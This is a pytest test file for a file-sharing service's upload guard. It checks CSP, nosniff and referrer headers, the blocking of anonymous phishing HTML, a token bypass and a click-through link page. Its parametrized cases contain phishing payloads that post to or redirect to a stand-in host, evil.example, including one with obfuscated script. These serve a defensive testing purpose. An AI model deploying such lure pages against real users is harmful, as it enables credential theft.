"""Behavior tests for throway/guard.py (1.70.0):
- X-Content-Type-Options: nosniff on every response
- CSP sandbox on single HTML, bundles, and SVG; form-action 'self' on dir HTML
- Referrer-Policy: no-referrer on user-served files
- Anonymous phishing/Quishing HTML uploads blocked with 403 forbidden
- Authenticated (retain token) escape hatch still works
- ?link=1 renders a click-through interstitial (no meta-refresh auto-redirect)
"""
import pytest

from conftest import Server, multipart

RETAIN_TOK = "guard-test-retain-token"


@pytest.fixture(scope="module")
def srv(tmp_path_factory):
    s = Server(
        str(tmp_path_factory.mktemp("guard")),
        env_extra={"THROWAWAY_RETAIN_TOKEN": RETAIN_TOK},
    )
    yield s
    s.stop()


def _hdr(headers, name):
    low = name.lower()
    for k, v in headers.items():
        if k.lower() == low:
            return v
    return None


def test_nosniff_and_csp_headers_by_scope(srv):
    # Homepage: nosniff present
    st, hd, _ = srv.get("/", headers={"User-Agent": "Mozilla/5.0"})
    assert st == 200
    assert _hdr(hd, "X-Content-Type-Options") == "nosniff"

    # Single HTML: sandbox without allow-same-origin, forms blocked
    # 1.71.0: HTML rendert nur mit Identitaet — die CSP-Assertions gelten fuer die Seite
    st, d = srv.jpost("/?name=report.html", data=b"<html><body><h1>clean report</h1></body></html>",
                      headers={"Authorization": f"Bearer {RETAIN_TOK}"})
    assert st == 200
    st, hd, _ = srv.get(f"/{d['id']}", headers={"User-Agent": "Mozilla/5.0"})
    assert st == 200
    assert _hdr(hd, "X-Content-Type-Options") == "nosniff"
    assert _hdr(hd, "Referrer-Policy") == "no-referrer"
    csp = _hdr(hd, "Content-Security-Policy") or ""
    assert "sandbox" in csp
    assert "allow-same-origin" not in csp
    assert "form-action 'none'" in csp

    # SVG: strict sandbox without allow-scripts
    svg = b"<svg xmlns='http://www.w3.org/2000/svg'><circle r='10'/></svg>"
    st, d = srv.upload_raw(svg, name="pic.svg")
    assert st == 200
    st, hd, _ = srv.get(f"/{d['id']}", headers={"User-Agent": "Mozilla/5.0"})
    assert st == 200
    csp_svg = _hdr(hd, "Content-Security-Policy") or ""
    assert "sandbox" in csp_svg
    assert "allow-scripts" not in csp_svg

    # Bundle index.html: sandbox without allow-same-origin
    body, ct = multipart([
        ("index.html", b"<html><body>bundle</body></html>", "text/html"),
        ("style.css", b"body{color:red}", "text/css"),
    ])
    st, b = srv.jpost("/", data=body, headers={"Content-Type": ct,
                                             "Authorization": f"Bearer {RETAIN_TOK}"})
    assert st == 200
    st, hd, _ = srv.get(f"/{b['id']}", headers={"User-Agent": "Mozilla/5.0"})
    assert st == 200
    csp_b = _hdr(hd, "Content-Security-Policy") or ""
    assert "sandbox" in csp_b and "allow-same-origin" not in csp_b

    # Dir HTML: keeps same-origin (for comments.js), restricts form-action & framing
    st, _ = srv.jpost("/?dir=1&name=guard-dir-ok")
    assert st == 200
    st, _, _ = srv.put("/d/guard-dir-ok/index.html", data=b"<html><body>dir page</body></html>",
                       headers={"Content-Type": "text/html", "Authorization": f"Bearer {RETAIN_TOK}"})
    assert st in (200, 201)
    st, hd, _ = srv.get("/d/guard-dir-ok/index.html", headers={"User-Agent": "Mozilla/5.0"})
    assert st == 200
    csp_d = _hdr(hd, "Content-Security-Policy") or ""
    assert "form-action 'self'" in csp_d and "sandbox" not in csp_d


@pytest.mark.parametrize("payload", [
    b"<html><body><form><input type='password' name='p'></form></body></html>",
    b"<html><body><form action='https://evil.example/steal'><button>Go</button></form></body></html>",
    b"<html><head><meta http-equiv='refresh' content='0; url=https://evil.example/phish'></head></html>",
    b"<html><body><script>document.write(atob('PGgxPnBoaXNoPC9oMT4='))</script></body></html>",
    b"<html><body><script>window.location.replace('https://evil.example/x')</script></body></html>",
])
def test_anonymous_phishing_html_blocked(srv, payload):
    st, err = srv.upload_raw(payload, name="lure.html")
    assert st == 403, (st, err)
    assert err.get("code") == "forbidden"


def test_clean_html_and_plain_text_allowed(srv):
    # Clean interactive HTML (like visualize) stays allowed anonymously
    clean = b"<!doctype html><html><body><h1>Chart</h1><script>console.log('ok')</script></body></html>"
    st, d = srv.upload_raw(clean, name="viz.html")
    assert st == 200 and d["id"]

    # Plain text containing HTML snippets is NOT blocked
    st, d2 = srv.upload_raw(b"<input type='password'>", name="snippet.txt")
    assert st == 200 and d2["id"]


def test_put_patch_and_dir_guard(srv):
    # Upload clean HTML, then try to PUT phishing HTML into it -> 403
    st, d = srv.upload_raw(b"<html><body>ok</body></html>", name="clean.html")
    assert st == 200
    st, _, _ = srv.put(f"/{d['id']}", data=b"<form action='https://evil.example/x'></form>")
    assert st == 403

    # Try to PATCH phishing HTML into it -> 403
    st, _, _ = srv.patch(f"/{d['id']}", data=b"<input type=password>")
    assert st == 403

    # Dir PUT of phishing HTML -> 403
    st, _ = srv.jpost("/?dir=1&name=guard-dir-block")
    assert st == 200
    st, _, _ = srv.put("/d/guard-dir-block/lure.html",
                       data=b"<meta http-equiv='refresh' content='0;url=https://evil.example'>")
    assert st == 403


def test_authenticated_retain_bypasses_html_guard(srv):
    payload = b"<html><body><form><input type='password'></form></body></html>"
    st, d = srv.jpost("/?name=auth-form.html&retain=1", data=payload,
                      headers={"Authorization": f"Bearer {RETAIN_TOK}"})
    assert st == 200 and d["id"]


def test_link_upload_is_clickthrough_not_auto_redirect(srv):
    st, d = srv.jpost("/?url=https%3A%2F%2Fexample.com%2Fdocs&link=1")
    assert st == 200 and d["id"]
    st, hd, body = srv.get(f"/{d['id']}", headers={"User-Agent": "Mozilla/5.0"})
    assert st == 200
    assert b"http-equiv" not in body.lower()
    assert b"https://example.com/docs" in body
    assert b"Continue to example.com" in body
